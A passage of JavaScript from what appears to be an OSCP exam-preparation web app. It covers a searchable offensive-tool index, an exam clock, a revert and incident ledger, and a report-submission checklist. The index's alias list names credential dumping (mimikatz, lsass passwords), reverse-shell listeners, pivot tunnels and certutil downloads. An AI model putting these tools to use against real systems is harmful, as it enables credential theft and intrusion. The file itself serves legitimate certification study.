 'les':['kernel exploit suggest','linux cve list','old kernel','exploit suggester'],
 'gtfobins':['sudo binary escape','suid binary','capabilities escape','sudo l abuse'],
 'privesccheck':['windows privesc enum','first windows check','services tasks registry','windows enumeration'],
 'winpeas':['windows privesc all','winpeas output','windows loot enum'],
 'seatbelt':['windows config collect','host user info','credential locations windows'],
 'sharpup':['unquoted service path','always install elevated','service permission windows','powerup checks'],
 'accesschk':['exact permission check','service acl','file permission confirm','who can write'],
 'sysinternals':['procmon','process explorer','file access monitor','dll load watch','tcpview'],
 'watson':['windows patch check','missing kb','kernel cve windows','build exploit check'],
 'mimikatz':['lsass passwords','logon passwords','sekurlsa','memory credentials','ntlm hash memory'],
 'sharpdpapi':['dpapi blobs','masterkey decrypt','browser dpapi','vault decrypt'],
 'ligolo':['internal subnet','pivot tunnel','route internal','reach internal network','tun pivot'],
 'chisel':['socks tunnel','reverse tunnel','port forward socks','pivot http'],
 'ssh-forward':['ssh tunnel','proxyjump','local forward','dynamic forward','jump host'],
 'proxychains':['through socks','proxy nmap','socks client','scan internal through pivot'],
 'socat':['port relay','tcp forward one','pty shell','udp relay','listener relay'],
 'http-transfer':['serve file','download tool target','upload server python','host file http'],
 'smbserver':['smb share attacker','windows download smb','serve file smb'],
 'native-transfer':['certutil download','wget file','invoke webrequest','download without tool','bitsadmin'],
 'scp':['copy file ssh','upload via ssh','sftp transfer','secure copy'],
 'shell-upgrade':['tty upgrade','pty spawn','shell no job control','ctrl c shell','interactive shell fix'],
 'listeners':['nc listener','receive shell','netcat listen','callback wait','rlwrap'],
};
for(const x of TOOL_ARSENAL)if(!x.find)x.find=TOOL_FIND[x.id]||[];
const BEST_TOOL_IDS=new Set([
 'nmap','curl','feroxbuster','ffuf','burp','nxc','smbclient','rpcclient',
 'ldapsearch','bloodhound','certipy','impacket-kerberos','impacket-remote','evil-winrm',
 'searchsploit','msfvenom','hashcat','john','linpeas','pspy','privesccheck','winpeas',
 'seatbelt','ligolo','http-transfer','smbserver','shell-upgrade','listeners'
]);
function toolTierLabel(t){return({core:'CORE',conditional:'CONDITIONAL',sensitive:'RULE-SENSITIVE',last:'LAST RESORT'})[t]||t.toUpperCase()}
function toolPriority(t){return({core:'Priority 1 — reach for this first',conditional:'Priority 2 — only when the trigger below is present',sensitive:'Priority 3 — rule check first, then the exact action',last:'Priority 4 — last resort, manual paths first'})[t]||''}
function toolTierClass(t){return t==='core'?'v16Core':t==='conditional'?'v16Conditional':t==='sensitive'?'v16Sensitive':'v16Last'}
function renderToolArsenal(){
 const grid=$('#toolGrid'),count=$('#toolCount');if(!grid||!count)return;
 const q=String($('#toolSearch')?.value||'').trim().toLowerCase(),scope=$('#toolScope')?.value||'best',cat=$('#toolCategory')?.value||'all',tier=$('#toolTier')?.value||'all';
 /* 21 Dec 2026: search by situation, not name. A typed query ranks every
    tool (not only the recommended scope) by name + find aliases + card
    text through the shared fuzzy scorer; Hinglish filler words are dropped
    so "share me password" still lands on the share-secret tools. */
 const stop=new Set(['me','in','on','the','a','an','to','for','ka','ki','ke','hai','se','par','wala','wali','chahiye','need','want','how','kya','kuch']);
 const qt=q.split(/\s+/).filter(t=>t&&!stop.has(t)).join(' ')||q;
 const pool=TOOL_ARSENAL.filter(x=>(cat==='all'||x.category===cat)&&(tier==='all'||x.tier===tier));
 /* 24 Dec 2026 chronology audit: render in exam order — phase first
    (discovery -> web -> services -> AD -> shell -> exploit -> creds ->
    privesc -> transfer -> pivot), Priority 1-4 within the phase. Raw
    insertion order put Penelope last and Certipy among CORE cards. */
 const phaseRank={'Discovery':1,'SMB and Auth':2,'SMB':2,'Services':2,'Web':3,'Active Directory':4,'Credentials':5,'Exploit Research':6,'Shell Handling':7,'Linux PrivEsc':8,'Windows PrivEsc':8,'File Transfer':9,'Pivoting':10,'Remote Access':11}; /* 24 Dec next-layer: exam sequence, Remote Access was unranked (Evil-WinRM last) */
 const tierRank={core:1,conditional:2,sensitive:3,last:4};
 const nameRank={burp:1,curl:1,feroxbuster:2,ffuf:3,powerview:1,rubeus:2,bloodhound:1,mimikatz:1,gtfobins:1,linpeas:2,hashid:1,hashcat:2,john:3,kerbrute:1,'evil-winrm':1,freerdp:2,ssh:3};
 /* 24 Dec 2026 recovery audit (D5): an exact tool-name query was as
    fuzzy as a situation query (feroxbuster -> 56 cards, evil-winrm ->
    76, penelope -> 45, none auto-opened; nmap/john/bloodhound did not
    even rank their own card first here). Exact id/name-head matches
    get a decisive boost, the list narrows to strong matches only
    (>=25% of the top score, so real alternatives like SharpGPOAbuse
    next to pyGPOAbuse stay), and the exact card auto-opens. A
    situation phrase that exactly matches a find alias ("gpo abuse")
    auto-opens that card without narrowing the situation list. */
 const nameExact=x=>{const head=String(x.name||'').toLowerCase().split(/[\s(+]/)[0];return qt.length>=3&&(x.id===qt||head===qt||(qt.length>=4&&head.startsWith(qt)))};
 const findExact=x=>(x.find||[]).includes(qt);
 let rows,exactIds=new Set(),matchTotal=0;
 /* 25 Dec 2026: nuclei has no card by design — surface the rule instead
    of flooding the filter with unrelated web tools. */
 let warnEl=document.getElementById('toolRuleWarning');
 if(q==='nuclei'){
  if(!warnEl){warnEl=document.createElement('div');warnEl.id='toolRuleWarning';warnEl.className='card';warnEl.setAttribute('role','alert');grid.before(warnEl)}
  warnEl.hidden=false;
  warnEl.textContent='Nuclei — rule warning, no card. OffSec prohibits mass vulnerability scanners and automatic exploitation; nuclei template scanning is scanner automation, so it is not a recommended or conditional tool here. Verify the exact use against the current OffSec guide before any use — the manual path is curl/Burp + targeted checks (Web methodology 6.1).';
 }else if(warnEl)warnEl.hidden=true;
 if(q&&q!=='nuclei'){
  const core=window.OSCP_SEARCH_CORE;
  let scored=pool.map(x=>{const item={title:x.name,tags:[...(x.find||[]),x.category,x.tier],text:[x.trigger,x.command,x.fallback,x.rule].join(' ')};return{x,score:fuzzyScore(item,qt)+((x.find||[]).includes(qt)?300:(x.find||[]).some(a=>a.includes(qt))?150:0)+(nameExact(x)?500:0),relevant:nameExact(x)||findExact(x)||!core?.isRelevant||core.isRelevant(item,qt)}}).filter(r=>r.score>0&&r.relevant).sort((a,b)=>b.score-a.score||(tierRank[a.x.tier]||9)-(tierRank[b.x.tier]||9)||a.x.name.length-b.x.name.length);
  const exact=scored.filter(r=>nameExact(r.x));
  if(exact.length&&scored.length){
   const floor=scored[0].score*0.25;
   scored=scored.filter(r=>nameExact(r.x)||r.score>=floor);
  }
  exactIds=new Set(scored.filter(r=>nameExact(r.x)||findExact(r.x)).map(r=>r.x.id));
  matchTotal=scored.length;
  rows=scored.slice(0,20).map(r=>r.x); /* cap: choosing is not the work */
 }else if(q==='nuclei'){
  rows=[];matchTotal=0;
 }else{
  rows=pool.filter(x=>scope==='all'||BEST_TOOL_IDS.has(x.id)).slice().sort((a,b)=>((phaseRank[a.category]||99)-(phaseRank[b.category]||99))||((tierRank[a.tier]||9)-(tierRank[b.tier]||9))||((nameRank[a.id]||50)-(nameRank[b.id]||50)));
 }
 count.textContent=q==='nuclei'?'0 shown · nuclei is rule-blocked here (see warning)':q?`${rows.length} shown of ${matchTotal} matching · searched all ${TOOL_ARSENAL.length} tools by problem`:`${rows.length} shown · ${scope==='best'?BEST_TOOL_IDS.size+' recommended':TOOL_ARSENAL.length+' total'}`;
 /* 24 Dec 2026 backlog: cards collapse to a scannable summary (name,
    priority, use-when trigger, Copy). Command/fallback/rule expand on
    demand; a narrow search (<=3 hits) opens its cards so the answer is
    already visible, and search landing opens the target card. */
 const openCards=q&&rows.length<=3;
 const cardOpen=x=>openCards||exactIds.has(x.id);
 grid.innerHTML=rows.map(x=>`<article class="toolCard" id="toolCard-${esc(x.id)}"><div class="row" style="justify-content:space-between"><h3>${esc(x.name)}</h3><button class="btn toolCopy" type="button" data-tool="${esc(x.id)}" title="Copy the ${esc(x.name)} command with your placeholders filled ($PASS stays unfilled)">Copy command</button></div><div class="toolMeta"><span class="chip">${esc(x.category)}</span><span class="v16Tier ${toolTierClass(x.tier)}">${toolTierLabel(x.tier)}</span></div><div class="toolWhen"><b>${esc(toolPriority(x.tier))}.</b></div><div class="toolWhen"><b>Use when:</b> ${esc(x.trigger)}</div><code class="toolFirstCmd">${esc(String(x.command||'').split('\n').find(l=>l.trim()&&!l.trim().startsWith('#'))||'')}</code><details class="cardDetail"${cardOpen(x)?' open':''}><summary>Command, fallback &amp; rule</summary><pre class="toolCmd">${esc(x.command)}</pre><div class="toolWhen"><b>Fallback / validation:</b> ${esc(x.fallback)}</div>${x.rule?`<div class="toolRule ${x.tier==='sensitive'?'sensitive':''}"><b>Rule:</b> ${esc(x.rule)}</div>`:''}${x.reviewed?`<div class="tiny">Reviewed ${esc(x.reviewed)} — re-check before the exam.</div>`:''}${x.ref?`<div class="toolWhen"><button class="btn" type="button" data-openref="${esc(x.ref)}">Reference →</button></div>`:''}${q&&x.find?.length?`<div class="tiny">Find by: ${esc(x.find.slice(0,4).join(' · '))}</div>`:''}</details></article>`).join('')||'<div class="toolEmpty">No tools match these filters.</div>';
 $$('.toolCopy').forEach(b=>b.onclick=async()=>{const x=TOOL_ARSENAL.find(y=>y.id===b.dataset.tool);if(!x)return;await guardedCopyText(sanitizeUnicode(substitute(x.command)),x.name+' command',null,{allowPlaceholders:true,statusEl:b}) /* same filler as Reference; $PASS/$AUTH_PASS never filled */});
 $$('[data-openref]').forEach(b=>b.onclick=()=>{if(typeof openRef==='function')openRef(b.dataset.openref)});
}
function initToolArsenal(){
 const scopeSel=$('#toolScope');if(scopeSel&&scopeSel.options.length>=2){scopeSel.options[0].textContent=BEST_TOOL_IDS.size+' of '+TOOL_ARSENAL.length+' — recommended';scopeSel.options[1].textContent='Show all '+TOOL_ARSENAL.length+' tools'}
 const c=$('#toolCategory');if(!c)return;
 const old=c.value||'all';const phaseOrder=['Discovery','SMB and Auth','SMB','Services','Web','Active Directory','Credentials','Exploit Research','Shell Handling','Linux PrivEsc','Windows PrivEsc','File Transfer','Pivoting','Remote Access'];
 const cats=[...new Set(TOOL_ARSENAL.map(x=>x.category))].sort((a,b)=>((phaseOrder.indexOf(a)+1||99)-(phaseOrder.indexOf(b)+1||99))||a.localeCompare(b));
 c.innerHTML='<option value="all">All categories</option>'+cats.map(x=>`<option value="${esc(x)}">${esc(x)}</option>`).join('');c.value=old;
 ['toolSearch','toolScope','toolCategory','toolTier'].forEach(id=>{const e=$('#'+id);if(e)e.addEventListener(id==='toolSearch'?'input':'change',renderToolArsenal)});
 $('#toolReset').onclick=()=>{$('#toolSearch').value='';$('#toolScope').value='best';$('#toolCategory').value='all';$('#toolTier').value='all';renderToolArsenal()};
 const expandBtn=$('#toolExpandAll');
 if(expandBtn)expandBtn.onclick=()=>{const ds=$$('#toolGrid details.cardDetail');const open=ds.some(d=>!d.open);ds.forEach(d=>d.open=open);expandBtn.textContent=open?'Collapse all cards':'Expand all cards'};
 renderToolArsenal();
}

/* Unicode / smart-quote hygiene */
function unicodeProblems(s){
 const hits=[],rules=[[/[\u2018\u2019\u201A\u201B]/g,'smart single quote'],[/[\u201C\u201D\u201E\u201F]/g,'smart double quote'],[/[\u2013\u2014\u2212]/g,'Unicode dash/minus'],[/\u00A0/g,'non-breaking space'],[/[\u200B-\u200D\uFEFF]/g,'zero-width character']];
 for(const [re,name] of rules){re.lastIndex=0;if(re.test(s))hits.push(name)}return hits;
}
function sanitizeUnicode(s){return String(s||'').replace(/[\u2018\u2019\u201A\u201B]/g,"'").replace(/[\u201C\u201D\u201E\u201F]/g,'"').replace(/[\u2013\u2014\u2212]/g,'-').replace(/\u00A0/g,' ').replace(/[\u200B-\u200D\uFEFF]/g,'')}
const v14LintBase=lintCommand;
lintCommand=function(cmd){const r=v14LintBase(cmd),p=unicodeProblems(cmd);if(p.length)r.issues.unshift({sev:'block',title:'Unicode / smart-quote formatting detected',why:`Found: ${p.join(', ')}. Sanitize/re-type before blaming the target or tool.`,code:'unicode-format'});return r};
function showUnicode(){const before=$('#guardCommand').value,after=sanitizeUnicode(before),p=unicodeProblems(before);$('#unicodeSanitizeResult').innerHTML=p.length?`Detected <b>${esc(p.join(', '))}</b>.${before!==after?'<div class="unicodeDiff" style="margin-top:7px">'+esc(after)+'</div>':''}`:'No risky Unicode formatting detected.';return after}
$('#sanitizeGuardCommand').onclick=()=>{const s=showUnicode();$('#guardCommand').value=s;$('#guardResults').innerHTML=guardIssuesHTML(lintCommand(s));toast('Formatting sanitized')};
$('#copySanitizedCommand').onclick=async()=>await guardedCopyText(sanitizeUnicode($('#guardCommand').value),'Sanitized command',$('#guardResults'),{statusEl:$('#copySanitizedCommand')});

/* Exam clock */
function fmtRemain(ms){if(ms<=0)return'00:00:00';let s=Math.floor(ms/1000),h=Math.floor(s/3600);s%=3600;const m=Math.floor(s/60);s%=60;return`${String(h).padStart(2,'0')}:${String(m).padStart(2,'0')}:${String(s).padStart(2,'0')}`}
function addLocalHours(d,h,m){return new Date(d.getFullYear(),d.getMonth(),d.getDate(),d.getHours()+h,d.getMinutes()+m)}
function clockDates(){if(!examClock.start)return null;const start=new Date(examClock.start);if(Number.isNaN(+start))return null;const attackEnd=addLocalHours(start,23,45),reportEnd=addLocalHours(attackEnd,24,0);const dstWarn=Math.abs((+attackEnd-+start)-(23*60+45)*60000)>=30*60000||Math.abs((+reportEnd-+attackEnd)-24*60*60000)>=30*60000;return{start,attackEnd,reportEnd,dstWarn}}
/* #801: data-pre-exam-only was dead metadata — nothing consumed it. One
   delegated guard: while the attack window is live, a pre-exam-only link
   needs an explicit confirm; every click is logged to the attempt ledger. */
document.addEventListener('click',e=>{
 const a=e.target?.closest?.('a[data-pre-exam-only]');if(!a)return;
 let live=false;try{const d=clockDates(),now=new Date();live=!!d&&now>=d.start&&now<d.attackEnd}catch(_){}
 try{const l=safeStoredArray('oscp_v16_attemptLedger');l.push({at:new Date().toISOString(),action:'pre-exam link',target:a.href,live});safeStoreSet('oscp_v16_attemptLedger',JSON.stringify(l.slice(-50)))}catch(_){}
 if(live&&!confirm('Pre-exam only — the attack window is live. Opening this leaves the app and may break exam rules. Continue?'))e.preventDefault();
},true);
function renderClock(){
 if(!$('#examStart'))return;const d=clockDates(),now=new Date();
 const hdr=document.querySelector('.examClockHeader');if(hdr){if(d&&now>=d.start){hdr.hidden=false;hdr.textContent='⏱ '+fmtRemain(now-d.start)+' elapsed'}else hdr.hidden=true}
 // Countdown refresh must NEVER overwrite datetime-local while the operator is editing it.
 if(!d){$('#attackCountdown').textContent='--:--:--';$('#reportCountdown').textContent='--:--:--';$('#clockPhase').textContent='Set the exam start time.';$('#clockDeadlines').innerHTML='';const u0=$('#clockUtcLine');if(u0)u0.textContent='No exam start set.';return}
 $('#attackCountdown').textContent=now>=d.attackEnd?'EXPIRED':fmtRemain(+d.attackEnd-now);$('#reportCountdown').textContent=now>=d.reportEnd?'EXPIRED':fmtRemain(+d.reportEnd-now);
 let phase='BEFORE EXAM';if(now>=d.start&&now<d.attackEnd)phase='ATTACK WINDOW';else if(now>=d.attackEnd&&now<d.reportEnd)phase='REPORTING WINDOW';else if(now>=d.reportEnd)phase='REPORT DEADLINE PASSED';
 const cp=$('#clockPhase'),tz=Intl.DateTimeFormat().resolvedOptions().timeZone||'local time';cp.textContent='';const cpb=document.createElement('b');cpb.textContent=phase;cp.append(cpb,document.createTextNode(' · attack ends '+d.attackEnd.toLocaleString()+' · report deadline '+d.reportEnd.toLocaleString()+' ('+tz+')'+(now<d.start?' · starts in '+fmtRemain(+d.start-now):'')+(d.dstWarn?' · DST transition inside this window — wall-clock deadlines, check the proctor time':'')));
 /* #939: the UTC line is live — local start with its UTC equivalent. */
 const utc=$('#clockUtcLine');if(utc)utc.textContent='Start: '+d.start.toLocaleString()+' (= '+d.start.toISOString().replace('T',' ').slice(0,19)+' UTC)';
 /* #509/#959/#960: deadlines are text, not disabled checkboxes — the
   confirm-email checkbox is the only real control here. */
 const dl=$('#clockDeadlines');
 if(dl){
  if(dl.querySelector('#clockConfirmEmail')){
   const a=$('#clockDlAttack'),r=$('#clockDlReport');
   if(a)a.textContent=now>=d.attackEnd?'✓':'✗';if(r)r.textContent=now>=d.reportEnd?'✓':'✗';
  }else{
   dl.innerHTML=`<div><span id="clockDlAttack">${now>=d.attackEnd?'✓':'✗'}</span> Attack window ended — proof values should already be in control panel</div><div><span id="clockDlReport">${now>=d.reportEnd?'✓':'✗'}</span> Report deadline reached</div><label><input id="clockConfirmEmail" type="checkbox" ${submissionState.confirmEmail?'checked':''}> Submission acknowledgement received</label><p class="tiny">Official proctor/control-panel timing overrides this local clock</p>`;
   $('#clockConfirmEmail').onchange=e=>{submissionState.confirmEmail=e.target.checked;saveSubmission()};
  }
 }
 
}
/* #543: the operator clock mirrors the clock view's phases and stops
   urging submit/upload once the window has passed. */
const clockStartInput=$('#examStart'),clockFeedback=$('#clockInputFeedback');
function clockLocalValue(d){const z=n=>String(n).padStart(2,'0');return `${d.getFullYear()}-${z(d.getMonth()+1)}-${z(d.getDate())}T${z(d.getHours())}:${z(d.getMinutes())}`;}
function clockFeedbackText(t){if(clockFeedback)clockFeedback.textContent=t;}
function syncClockInputFromSaved(){clockStartInput.value=examClock.start||'';clockStartInput.defaultValue=clockStartInput.value;}
syncClockInputFromSaved();
clockStartInput.oninput=()=>clockFeedbackText('Unsaved start time — click Save.');
$('#saveExamClock').onclick=()=>{
 const v=clockStartInput.value,d=new Date(v);
 if(!v||!clockStartInput.validity.valid||!Number.isFinite(+d)){clockFeedbackText('Select a valid local date and time.');return;}
 examClock.start=v;clockStartInput.defaultValue=v;safeStoreSet(STORE+'examClock',JSON.stringify(examClock));v9Dirty=true;
 /* #924: a new exam clock start resets solo mode — a practice filter must
    not silently hide most of the reference on exam day. */
 try{window.OSCP_V25?.setSolo?.(false)}catch(_){}
 renderClock();clockFeedbackText('Saved: '+d.toLocaleString());toast('Exam clock saved');
};
$('#clockNowStart').onclick=()=>{clockStartInput.value=clockLocalValue(new Date());$('#saveExamClock').click();};
$('#clearExamClock').onclick=()=>{examClock={start:''};safeStoreRemove(STORE+'examClock');v9Dirty=true;syncClockInputFromSaved();renderClock();clockFeedbackText('Exam start time cleared.');};
setInterval(()=>{if(!document.hidden)renderClock()},1000);

/* Revert ledger */
function upgradeV14Target(t){t=upgradeV13Target(t);t.revertEpoch=+t.revertEpoch||0;t.needsReestablish=!!t.needsReestablish;t.reestablishNote=t.reestablishNote||'';return t}
targets=targets.map(upgradeV14Target);
const v14NewTargetBase=newTarget;newTarget=function(){return upgradeV14Target(v14NewTargetBase())};
function saveReverts(){safeStoreSet(STORE+'revertState',JSON.stringify(revertState));v9Dirty=true;renderReverts();}
function renderRevertSelectors(){const o=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('');['revertTarget','incidentTarget'].forEach(id=>{const s=$('#'+id);if(s){s.innerHTML=o||'<option value="">No targets</option>';s.value=activeTargetId||targets[0]?.id||''}})}
function renderReverts(){
 if(!$('#revertUsed'))return;renderRevertSelectors();const used=+revertState.bankUsed||0;$('#revertUsed').textContent=used;$('#revertRemaining').textContent=Math.max(0,24-used);$('#revertResetState').textContent=revertState.resetUsed?'used':'available';$('#incidentCount').textContent=(revertState.ledger||[]).filter(x=>x.kind==='incident').length;
 const pending=targets.filter(t=>t.needsReestablish);$('#reestablishQueue').innerHTML=pending.length?pending.map(t=>`<div class="ledgerItem revert"><div class="row" style="justify-content:space-between"><div><b>${esc(targetLabel(t))}</b> · epoch ${t.revertEpoch}<div class="tiny">${esc(t.reestablishNote||'Re-establish prior access/path.')}</div></div><button class="btn reestDone" data-tid="${esc(t.id)}">Re-established</button></div></div>`).join(''):'None.';
 $$('.reestDone').forEach(b=>b.onclick=()=>{const t=targets.find(x=>x.id===b.dataset.tid);t.needsReestablish=false;logEvent(t,'revert','Prior access/path re-established after revert');saveTargets();renderReverts()});
 $('#incidentLedger').innerHTML=(revertState.ledger||[]).length?(revertState.ledger||[]).slice().reverse().map(x=>`<div class="ledgerItem ${x.kind}"><div class="row" style="justify-content:space-between"><b>${esc(x.kind.toUpperCase())} · ${esc(x.target||'global')}</b><span class="tiny">${new Date(x.at).toLocaleString()}</span></div><div>${esc(x.text)}</div>${x.detail?`<div class="tiny">${esc(x.detail)}</div>`:''}</div>`).join(''):'<div class="muted">No reverts/incidents logged.</div>';
}
$('#logRevert').onclick=()=>{const t=targets.find(x=>x.id===$('#revertTarget').value);if(!t)return;if((+revertState.bankUsed||0)>=24){alert('Current local 24-revert bank is exhausted. Log the one-time reset only if you actually reset it in the OffSec control panel.');return}if(!confirm(`Log a revert for ${targetLabel(t)}?\n\nA revert returns the target to original state and target-side changes are lost.`))return;if($('#revertCheckpoint').checked)snapshotNow(`pre-revert ${targetLabel(t)}`);const reason=$('#revertReason').value,note=$('#revertRestoreNote').value.trim();revertState.bankUsed=(+revertState.bankUsed||0)+1;t.revertEpoch++;t.needsReestablish=true;t.reestablishNote=note||'Re-establish prior foothold/tunnel/target-side changes.';revertState.ledger.push({kind:'revert',at:Date.now(),target:targetLabel(t),targetId:t.id,text:`Revert logged: ${reason}`,detail:t.reestablishNote});logEvent(t,'revert',`Revert epoch ${t.revertEpoch}: ${reason}`);saveTargets();saveReverts();$('#revertRestoreNote').value='';toast('Revert logged')};
$('#logRevertReset').onclick=()=>{if(revertState.resetUsed){alert('One-time reset is already marked used.');return}if(!confirm('Only continue if you actually reset the OffSec revert limit.'))return;revertState.ledger.push({kind:'support',at:Date.now(),target:'global',text:`Revert-limit reset logged after ${revertState.bankUsed||0} use(s).`,detail:'Fresh local 24-revert bank started.'});revertState.resetUsed=true;revertState.bankUsed=0;saveReverts()};
$('#logIncident').onclick=()=>{const t=targets.find(x=>x.id===$('#incidentTarget').value),s=$('#incidentSymptom').value.trim(),a=$('#incidentActions').value.trim();if(!s)return;revertState.ledger.push({kind:'incident',at:Date.now(),target:targetLabel(t),targetId:t?.id||'',text:s,detail:`${a}${$('#incidentProctor').checked?' · proctor/support contacted':''}`});if(t)logEvent(t,'incident',s);saveTargets();saveReverts();$('#incidentSymptom').value='';$('#incidentActions').value='';$('#incidentProctor').checked=false};
function incidentMarkdown(){return`# OSCP Revert / Technical Incident Ledger\n\nGenerated: ${new Date().toISOString()}\n\nCurrent bank: ${revertState.bankUsed||0}/24 used\nOne-time reset used: ${revertState.resetUsed?'yes':'no'}\n\n`+(revertState.ledger||[]).map(x=>`## ${new Date(x.at).toISOString()} — ${x.kind.toUpperCase()} — ${x.target||'global'}\n\n${x.text}\n\n${x.detail||''}\n`).join('\n')}
$('#exportIncidentLedger').onclick=()=>downloadText('OSCP-revert-incident-ledger.md',incidentMarkdown(),'text/markdown');

/* Submission gate */
const SUB_CHECKS=[['reportOrderVerified','Target sections, IPs and report order verified against the control panel'],['pdfReviewed','Final PDF visually reviewed after export'],['createdOnKali','7z created and uploaded from Kali'],['archiveOnlyPdf','Archive contains only the final PDF'],['noPassword','7z archive is NOT password protected'],['archiveUnder200','Archive is ≤ 200 MB'],['uploaded','Archive uploaded within reporting window'],['md5Match','Upload-site MD5 equals local MD5'],['submitClicked','Final Submit File button clicked'],['confirmEmail','Acknowledgement/confirmation received']];
function saveSubmission(){safeStoreSet(STORE+'submissionState',JSON.stringify(submissionState));renderSubmission();renderClock()}
function expectedReportNames(){const o=($('#subOsid')?.value||submissionState.osid||'').trim().toUpperCase(),ok=/^OS-\d{5}$/.test(o);return o&&ok?{pdf:`OSCP-${o}-Exam-Report.pdf`,archive:`OSCP-${o}-Exam-Report.7z`,osidOk:true}:{pdf:'OSCP-OS-XXXXX-Exam-Report.pdf',archive:'OSCP-OS-XXXXX-Exam-Report.7z',osidOk:false,osidNote:o?'OSID not in OS-##### format — use the OSID from the Exam Control Panel.':'OSID not entered — filename checks cannot pass until it is.'}}
const OFFSEC_ARCHIVE_MAX_BYTES=200000000;function archiveWithinLimit(bytes){return Number.isFinite(+bytes)&&+bytes<=OFFSEC_ARCHIVE_MAX_BYTES}
function renderSubmission(){if(!$('#submissionChecklist'))return;$('#subOsid').value=submissionState.osid||'';$('#subOsid').defaultValue=$('#subOsid').value;const ml=$('#subMd5Local'),ms=$('#subMd5Site');if(ml){ml.value=submissionState.md5Local||'';ml.defaultValue=ml.value}if(ms){ms.value=submissionState.md5Site||'';ms.defaultValue=ms.value}const r7a=$('#subRan7zA'),r7l=$('#subRan7zL'),rMd=$('#subRanMd5');if(r7a)r7a.checked=!!submissionState.ran7zA;if(r7l)r7l.checked=!!submissionState.ran7zL;if(rMd)rMd.checked=!!submissionState.ranMd5;const rb=$('#subRestore');if(rb){let has=false;try{has=!!safeStoredRecord(STORE+'lastSubmissionState',null)}catch(_){}rb.disabled=!has}const n=expectedReportNames();$('#expectedNames').textContent=`PDF: ${n.pdf}\n7z:  ${n.archive}`+(n.osidOk?'':`\n${n.osidNote||'OSID not entered'}`);const sc=$('#submissionCommands');if(sc)sc.textContent=`7z a ${n.archive} ${n.pdf}\n7z l ${n.archive}\nmd5sum ${n.archive}\n# Upload from Kali → compare the upload-site MD5 → click Submit File → confirm acknowledgement email`;$('#submissionChecklist').innerHTML=SUB_CHECKS.map(([k,l])=>`<label><input class="subCheck" data-sk="${k}" type="checkbox" ${submissionState[k]?'checked':''}> ${esc(l)}</label>`).join('');$$('.subCheck').forEach(x=>x.onchange=()=>{submissionState[x.dataset.sk]=x.checked;saveSubmission()});const critical=SUB_CHECKS.map(x=>x[0]).filter(k=>!submissionState[k]);const critLabels=critical.map(k=>SUB_CHECKS.find(x=>x[0]===k)?.[1]||k);
/* R1 #824 / R2 #863 (2 Dec 2026): the workspace and report gates already
   share ONE per-target evidence store — both render through renderGate
   from the same t.evidence, so they cannot drift from each other. The
   submission checklist is deliberately NOT derived from that store:
   reportOrderVerified is a per-submission HUMAN attestation ("target
   sections, IPs and report order verified against the control panel"),
   a different fact from per-target evidence completeness. Deriving it
   from t.evidence would let the submission gate pass without anyone
   checking report order/IPs against the control panel — it would weaken
   the gate, so it stays a checkbox the candidate must tick. What the
   shared store does buy is a drift warning: when the attestation is
   ticked while the active target's required evidence is still missing,
   the gate says so instead of staying silent. (The reverse direction —
   evidence complete but the attestation unticked — is already covered:
   the checklist shows it unchecked and the summary stays NOT
   SUBMISSION-COMPLETE.) An evidence change re-renders this summary via
   renderGate's onchange, so the warning stays live. */
const _subT=activeTarget(),_subMiss=_subT?evidenceMissing(_subT):[];
const _subDrift=submissionState.reportOrderVerified&&_subMiss.length?`<div class="auditIssue"><b>Report order attested, but evidence is incomplete.</b><div class="tiny">The active target (${esc(targetLabel(_subT))}) still misses: ${esc(_subMiss.join(', '))}. Re-check the report gate before submitting — the attestation does not replace the evidence.</div></div>`:'';
$('#submissionSummary').innerHTML=(!critical.length?'<div class="auditIssue ok"><b>Mechanical submission gate satisfied.</b></div>':(critical.length===1&&critical[0]==='confirmEmail'?'<div class="auditIssue"><b>Mechanical checks satisfied — acknowledgement still pending.</b><div class="tiny">Do not close the laptop until the acknowledgement/confirmation email has arrived.</div></div>':`<div class="auditIssue p0"><b>NOT SUBMISSION-COMPLETE</b><div class="tiny">Critical missing: ${critLabels.join(', ')}</div></div>`))+_subDrift}
$('#subOsid').oninput=()=>{submissionState.osid=$('#subOsid').value.trim().toUpperCase();saveSubmission()};
$('#subPdf').onchange=async e=>{const f=e.target.files[0];if(!f)return;const n=expectedReportNames(),sig=new TextDecoder().decode(new Uint8Array(await f.slice(0,5).arrayBuffer())),head=new TextDecoder().decode(new Uint8Array(await f.slice(0,2000000).arrayBuffer())),pages=(head.match(/\/Type\s*\/Page[^s]/g)||[]).length,ok=n.osidOk&&f.name===n.pdf&&sig.startsWith('%PDF-')&&f.size>0&&pages>0;$('#subPdfResult').innerHTML=`<div class="fileCheck ${ok?'ok':'bad'}"><b>${esc(f.name)}</b><br>${n.osidOk?'✅':'❌'} OSID format (OS-#####)<br>${f.name===n.pdf?'✅':'❌'} exact filename<br>${sig.startsWith('%PDF-')?'✅':'❌'} PDF signature<br>${f.size>0?'✅':'❌'} non-empty<br>${pages>0?'✅ '+pages+' page(s)':'❌ 0 pages'}<br>${bytes(f.size)}</div>`};
$('#subArchive').onchange=async e=>{const f=e.target.files[0];if(!f){submissionState.archiveChecked=null;safeStoreSet(STORE+'submissionState',JSON.stringify(submissionState));$('#subArchiveResult').innerHTML='';return}const n=expectedReportNames(),h=new Uint8Array(await f.slice(0,6).arrayBuffer()),sig=[0x37,0x7a,0xbc,0xaf,0x27,0x1c].every((v,i)=>h[i]===v),size=archiveWithinLimit(f.size),name=n.osidOk&&f.name===n.archive;submissionState.archiveUnder200=size;submissionState.archiveChecked={name:f.name,size:f.size,lastModified:f.lastModified||0,at:Date.now()};safeStoreSet(STORE+'submissionState',JSON.stringify(submissionState));$('#subArchiveResult').innerHTML=`<div class="fileCheck ${sig&&size&&name?'ok':'bad'}"><b>${esc(f.name)}</b><br>${name?'✅':'❌'} exact filename<br>${sig?'✅':'❌'} 7z signature<br>${size?'✅':'❌'} ≤ 200 MB conservative limit (${bytes(f.size)})<br><span class="tiny">Format + name + size look right — contents NOT verified. Run <code>7z l</code> locally and confirm the archive contains only the exact final PDF. Then compare the local MD5 with the upload-site MD5 before clicking Submit File.</span></div>`;renderSubmission()};
/* #860/#861/#862/#955: the submission gate verifies MD5 + 7z contents from
   pasted evidence instead of trusting manual ticks; Reset keeps one restore. */
